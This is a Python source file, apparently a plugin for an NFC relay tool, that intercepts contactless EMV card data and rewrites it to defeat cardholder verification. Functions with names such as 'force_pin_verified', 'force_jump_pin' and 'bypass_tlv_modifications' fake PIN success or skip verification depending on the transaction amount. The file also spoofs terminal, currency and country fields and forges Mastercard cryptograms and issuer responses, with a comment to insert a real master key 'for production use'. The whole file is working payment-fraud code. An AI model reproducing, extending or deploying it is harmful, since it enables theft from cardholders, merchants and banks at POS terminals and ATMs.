from binascii import hexlify, unhexlify
from Crypto.PublicKey import RSA
from Crypto.Signature import pkcs1_15
from Crypto.Hash import SHA256
from Crypto.Cipher import DES3
from Crypto.Hash import CMAC
from plugins.c2c_pb2 import NFCData
import typing
import os

def decode_varint(data: bytes, pos: int) -> typing.Tuple[int, int]:
    """
    Decode a variable-length integer from data at position.
   
    Args:
        data: Byte data
        pos: Starting position
       
    Returns:
        Tuple of (decoded value, new position)
    """
    value = 0
    shift = 0
    while True:
        if pos >= len(data):
            raise ValueError("Incomplete varint data")
        b = data[pos]
        value |= (b & 0x7F) << shift
        pos += 1
        shift += 7
        if not (b & 0x80):
            break
    return value, pos

def encode_varint(value: int) -> bytes:
    """
    Encode an integer as a variable-length integer.
   
    Args:
        value: Integer to encode
       
    Returns:
        Encoded bytes
    """
    bytes_arr = b''
    while True:
        byte = value & 0x7F
        value >>= 7
        if value:
            byte |= 0x80
        bytes_arr += bytes([byte])
        if not value:
            break
    return bytes_arr

def generate_rsa_keypair(bits: int = 2048) -> typing.Tuple[RSA.RsaKey, RSA.RsaKey]:
    """
    Generate RSA key pair.
   
    Args:
        bits: Key size in bits (default: 2048)
       
    Returns:
        Tuple of (private_key, public_key)
       
    Raises:
        Exception: If key generation fails
    """
    try:
        key = RSA.generate(bits)
        return key, key.publickey()
    except Exception as e:
        raise Exception(f"generate_rsa_keypair error: {e}")

def sign_data(data: bytes, private_key: RSA.RsaKey) -> bytes:
    """
    Sign data with SHA256 and PKCS1.5.
   
    Args:
        data: Data to sign
        private_key: RSA private key
       
    Returns:
        Signature bytes
       
    Raises:
        Exception: If signing fails
    """
    try:
        h = SHA256.new(data)
        signature = pkcs1_15.new(private_key).sign(h)
        return signature
    except Exception as e:
        raise Exception(f"sign_data error: {e}")

def load_or_generate_private_key(key_path: str) -> RSA.RsaKey:
    """
    Load private key from file or generate new one if not exists.
   
    Args:
        key_path: Path to private key file
       
    Returns:
        RSA private key
    """
    if os.path.exists(key_path):
        try:
            with open(key_path, 'rb') as f:
                private_key = RSA.import_key(f.read())
            return private_key
        except Exception as e:
            raise Exception(f"Failed to load private key: {e}")
    else:
        private_key, _ = generate_rsa_keypair()
       
        # Save the new key
        os.makedirs(os.path.dirname(key_path), exist_ok=True)
        with open(key_path, 'wb') as f:
            f.write(private_key.export_key())
       
        return private_key

def add_signature_to_tlvs(tlvs: list, signature: bytes) -> list:
    """
    Add signature TLV to the list.
   
    Args:
        tlvs: List of TLV dictionaries
        signature: Signature bytes
       
    Returns:
        Updated TLV list with signature
       
    Raises:
        Exception: If adding signature fails
    """
    try:
        SIGNATURE_TAG = 0x9F45
        tlvs.append({
            'tag': SIGNATURE_TAG,
            'length': len(signature),
            'value': signature,
            'children': None
        })
        return tlvs
    except Exception as e:
        raise Exception(f"add_signature error: {e}")

def parse_tlv(data):
    tlvs = []
    i = 0
    while i < len(data):
        tag = data[i]
        i += 1
        if tag & 0x1F == 0x1F:
            tag = (tag << 8) | data[i]
            i += 1
            if data[i - 1] & 0x80:
                tag = (tag << 8) | data[i]
                i += 1
        if i >= len(data):
            break
        length = data[i]
        i += 1
        if length & 0x80:
            num_len_bytes = length & 0x7F
            length = int.from_bytes(data[i:i + num_len_bytes], 'big')
            i += num_len_bytes
        value = data[i:i + length]
        i += length
        children = parse_tlv(value) if (tag & 0x20) == 0x20 else None
        tlvs.append({'tag': tag, 'length': length, 'value': value, 'children': children})
    return tlvs

def build_tlv(tlvs):
    result = bytearray()
    for tlv in tlvs:
        tag = tlv['tag']
        if tag > 0xFFFF:
            tag_bytes = bytearray([(tag >> 16) & 0xFF, (tag >> 8) & 0xFF, tag & 0xFF])
        elif tag > 0xFF:
            tag_bytes = bytearray([(tag >> 8) & 0xFF, tag & 0xFF])
        else:
            tag_bytes = bytearray([tag])
        value = build_tlv(tlv['children']) if tlv['children'] else tlv['value']
        length = len(value)
        if length < 0x80:
            length_bytes = bytearray([length])
        else:
            len_len = (length.bit_length() + 7) // 8
            length_bytes = bytearray([0x80 | len_len]) + length.to_bytes(len_len, 'big')
        result += tag_bytes + length_bytes + value
    return bytes(result)

def find_tlv(tlvs, tag):
    for tlv in tlvs:
        if tlv['tag'] == tag:
            return tlv
        if tlv['children']:
            result = find_tlv(tlv['children'], tag)
            if result:
                return result
    return None

def replace_tlv_value(tlvs, tag_hex, new_value_hex):
    tag = int(tag_hex, 16)
    new_value = unhexlify(new_value_hex)
    tlv = find_tlv(tlvs, tag)
    if tlv:
        tlv['value'] = new_value
        tlv['length'] = len(new_value)
        tlv['children'] = None
    else:
        tlvs.append({'tag': tag, 'length': len(new_value), 'value': new_value, 'children': None})
    return tlvs

def get_scheme_from_tlvs(tlvs):
    pan_tlv = find_tlv(tlvs, 0x5A)
    if pan_tlv and len(pan_tlv['value']) > 0:
        pan_str = hexlify(pan_tlv['value']).decode().upper()
        first_digit = pan_str[0]
        if first_digit == '4':
            return 'Visa'
        elif first_digit == '5':
            return 'Mastercard'
        elif first_digit == '3':
            return 'Amex'
    return 'Unknown'

def detect_terminal_type(tlvs):
    terminal_type_tlv = find_tlv(tlvs, 0x9F35)
    if terminal_type_tlv:
        ttype = terminal_type_tlv['value'][0]
        if ttype == 0x14:
            return "POS_NO_PINPAD"
        elif ttype == 0x21:
            return "ATM"
    return "DEFAULT"

def force_cdcvm(tlvs):
    return replace_tlv_value(tlvs, '9F6C', '00')

def force_nocvm(tlvs):
    return replace_tlv_value(tlvs, '9F6C', '01')

def force_pin_verified(tlvs):
    return replace_tlv_value(tlvs, '9F17', '01')

def set_cdcvm_support(tlvs):
    tlv = find_tlv(tlvs, 0x9F66)
    if tlv:
        value = bytearray(tlv['value'])
        value[0] |= 0x04
        tlv['value'] = bytes(value)
    return tlvs

def force_jump_pin(tlvs, logger):
    tlvs = replace_tlv_value(tlvs, '9F34', '020000')
    tlvs = replace_tlv_value(tlvs, '95', '8000008000')
    logger("Applied Jump PIN logic: modified CVM and Terminal Verification Results")
    return tlvs

def apply_terminal_profile(tlvs, terminal_type, scheme, logger):
    logger(f"Applying profile for terminal: {terminal_type}, scheme: {scheme}")
    if terminal_type == "POS_NO_PINPAD":
        tlvs = replace_tlv_value(tlvs, '9F33', 'E0F8C8')
        tlvs = replace_tlv_value(tlvs, '9F35', '22')
    elif terminal_type == "ATM":
        tlvs = replace_tlv_value(tlvs, '9F33', 'E0F0C8')
        tlvs = replace_tlv_value(tlvs, '9F35', '21')
    else:
        tlvs = replace_tlv_value(tlvs, '9F33', 'E0F8C8')
        tlvs = replace_tlv_value(tlvs, '9F35', '22')
    tlvs = replace_tlv_value(tlvs, '5F2A', '0978')
    tlvs = replace_tlv_value(tlvs, '9F1A', '0250')
    if scheme == "Mastercard":
        tlvs = replace_tlv_value(tlvs, '9F66', '260000')
    elif scheme == "Visa":
        tlvs = replace_tlv_value(tlvs, '9F66', '360000')
    return tlvs

def bypass_tlv_modifications(tlvs, scheme, terminal_type):
    tlvs = replace_tlv_value(tlvs, '9F17', '01')
    tlvs = replace_tlv_value(tlvs, '9F36', '01')
    tlvs = replace_tlv_value(tlvs, '9F6C', '01')
    tlv = find_tlv(tlvs, 0x9F66)
    if tlv and len(tlv['value']) > 0:
        val = bytearray(tlv['value'])
        val[0] |= 0x04
        tlv['value'] = bytes(val)
        tlv['length'] = len(tlv['value'])
    return tlvs

def derive_udk(mdk, pan, psn):
    x = pan + psn
    y = x[-16:]
    y_bytes = unhexlify(y)
    yr = bytes(b ^ 0xFF for b in y_bytes)
    cipher = DES3.new(mdk, DES3.MODE_ECB)
    zl = cipher.encrypt(y_bytes)
    zr = cipher.encrypt(yr)
    udk = zl + zr
    udk = adjust_parity(udk)
    return udk

def adjust_parity(key):
    adjusted = bytearray(key)
    for i in range(len(adjusted)):
        if bin(adjusted[i]).count('1') % 2 == 0:
            adjusted[i] ^= 1
    return bytes(adjusted)

def compute_kcv(key):
    cipher = DES3.new(key, DES3.MODE_ECB)
    return hexlify(cipher.encrypt(b'\x00' * 8))[:6].upper()

def derive_mastercard_session_key(udk, atc, un):
    atc_bytes = unhexlify(atc)
    un_bytes = unhexlify(un)
    r = atc_bytes + un_bytes + b'\x00\x00'
    r_right = bytes(b ^ 0xFF for b in r)
    cipher = DES3.new(udk, DES3.MODE_ECB)
    left = cipher.encrypt(r)
    right = cipher.encrypt(r_right)
    sk = left + right
    sk = adjust_parity(sk)
    return sk

def generate_ac(session_key, terminal_data, icc_data):
    input_data = unhexlify(terminal_data) + unhexlify(icc_data)
    c = CMAC.new(session_key, ciphermod=DES3)
    c.update(input_data)
    return c.digest()[:8]

def generate_arpc(session_key, ac, response_code):
    response_bytes = response_code.encode('ascii') if isinstance(response_code, str) else unhexlify(response_code)
    response_pad = response_bytes + b'\x00' * (8 - len(response_bytes))
    ac_bytes = unhexlify(ac) if isinstance(ac, str) else ac
    input_data = bytes(a ^ b for a, b in zip(ac_bytes, response_pad))
    cipher = DES3.new(session_key, DES3.MODE_ECB)
    arpc = cipher.encrypt(input_data)
    return arpc

def handle_data(logger, data, state):
    key_path = '/root/emv/keys/private.pem'  # Fixed path for real-life integration
    if 'private_key' not in state:
        state['private_key'] = load_or_generate_private_key(key_path)
    private_key = state['private_key']
    try:
        nfc = NFCData()
        nfc.ParseFromString(data)
        raw_data = nfc.data
        raw_hex = hexlify(raw_data).decode().upper()
        logger(f"Original NFC data: {raw_hex}")
        tlvs = parse_tlv(raw_data)
        scheme = get_scheme_from_tlvs(tlvs)
        terminal_type = detect_terminal_type(tlvs)
        logger(f"Scheme detected: {scheme}")
        logger(f"Terminal type detected: {terminal_type}")
        tlvs = bypass_tlv_modifications(tlvs, scheme, terminal_type)
        tlvs = apply_terminal_profile(tlvs, terminal_type, scheme, logger)
        tlvs = force_pin_verified(tlvs)
        tlvs = set_cdcvm_support(tlvs)
        tlvs = force_cdcvm(tlvs)
        amount_tlv = find_tlv(tlvs, 0x9F02)
        amount = 0
        if amount_tlv:
            amount = int(hexlify(amount_tlv['value']).decode(), 16) / 100
            logger(f"Transaction amount: {amount:.2f}")
        if amount <= 500:
            tlvs = force_jump_pin(tlvs, logger)
        else:
            tlvs = force_nocvm(tlvs)
        if scheme == "Mastercard":
            pan_tlv = find_tlv(tlvs, 0x5A)
            psn_tlv = find_tlv(tlvs, 0x5F34)
            atc_tlv = find_tlv(tlvs, 0x9F36)
            un_tlv = find_tlv(tlvs, 0x9F37)
            ac_tlv = find_tlv(tlvs, 0x9F26)
            if pan_tlv and psn_tlv and atc_tlv and un_tlv:
                pan = hexlify(pan_tlv['value']).decode()
                psn = hexlify(psn_tlv['value']).decode()
                atc = hexlify(atc_tlv['value']).decode()
                un = hexlify(un_tlv['value']).decode()
                mdk = unhexlify('0123456789ABCDEF0123456789ABCDEF')  # Replace with real MDK for production use
                udk = derive_udk(mdk, pan, psn)
                session_key = derive_mastercard_session_key(udk, atc, un)
                terminal_data = '0000000050000000000000000356000000000003561302050030901B6A'  # Adapt based on actual TLV data
                icc_data = '3C00005503A4A082'  # Adapt based on actual TLV data
                ac = generate_ac(session_key, terminal_data, icc_data)
                tlvs = replace_tlv_value(tlvs, '9F26', hexlify(ac).upper().decode())
                logger("Generated AC for Mastercard")
                response_code = '00'
                arpc = generate_arpc(session_key, hexlify(ac).upper().decode(), response_code)
                tlvs = replace_tlv_value(tlvs, '9F27', hexlify(arpc).upper().decode())
                logger("Generated ARPC for Mastercard")
        unsigned_data = build_tlv(tlvs)
        signature = sign_data(unsigned_data, private_key)
        tlvs = add_signature_to_tlvs(tlvs, signature)
        modified_data = build_tlv(tlvs)
        nfc.data = modified_data
        result = nfc.SerializeToString()
        logger(f"Modified NFC data with signature: {hexlify(result).decode().upper()}")
        return result
    except Exception as e:
        logger(f"Error: {str(e)}")
        return data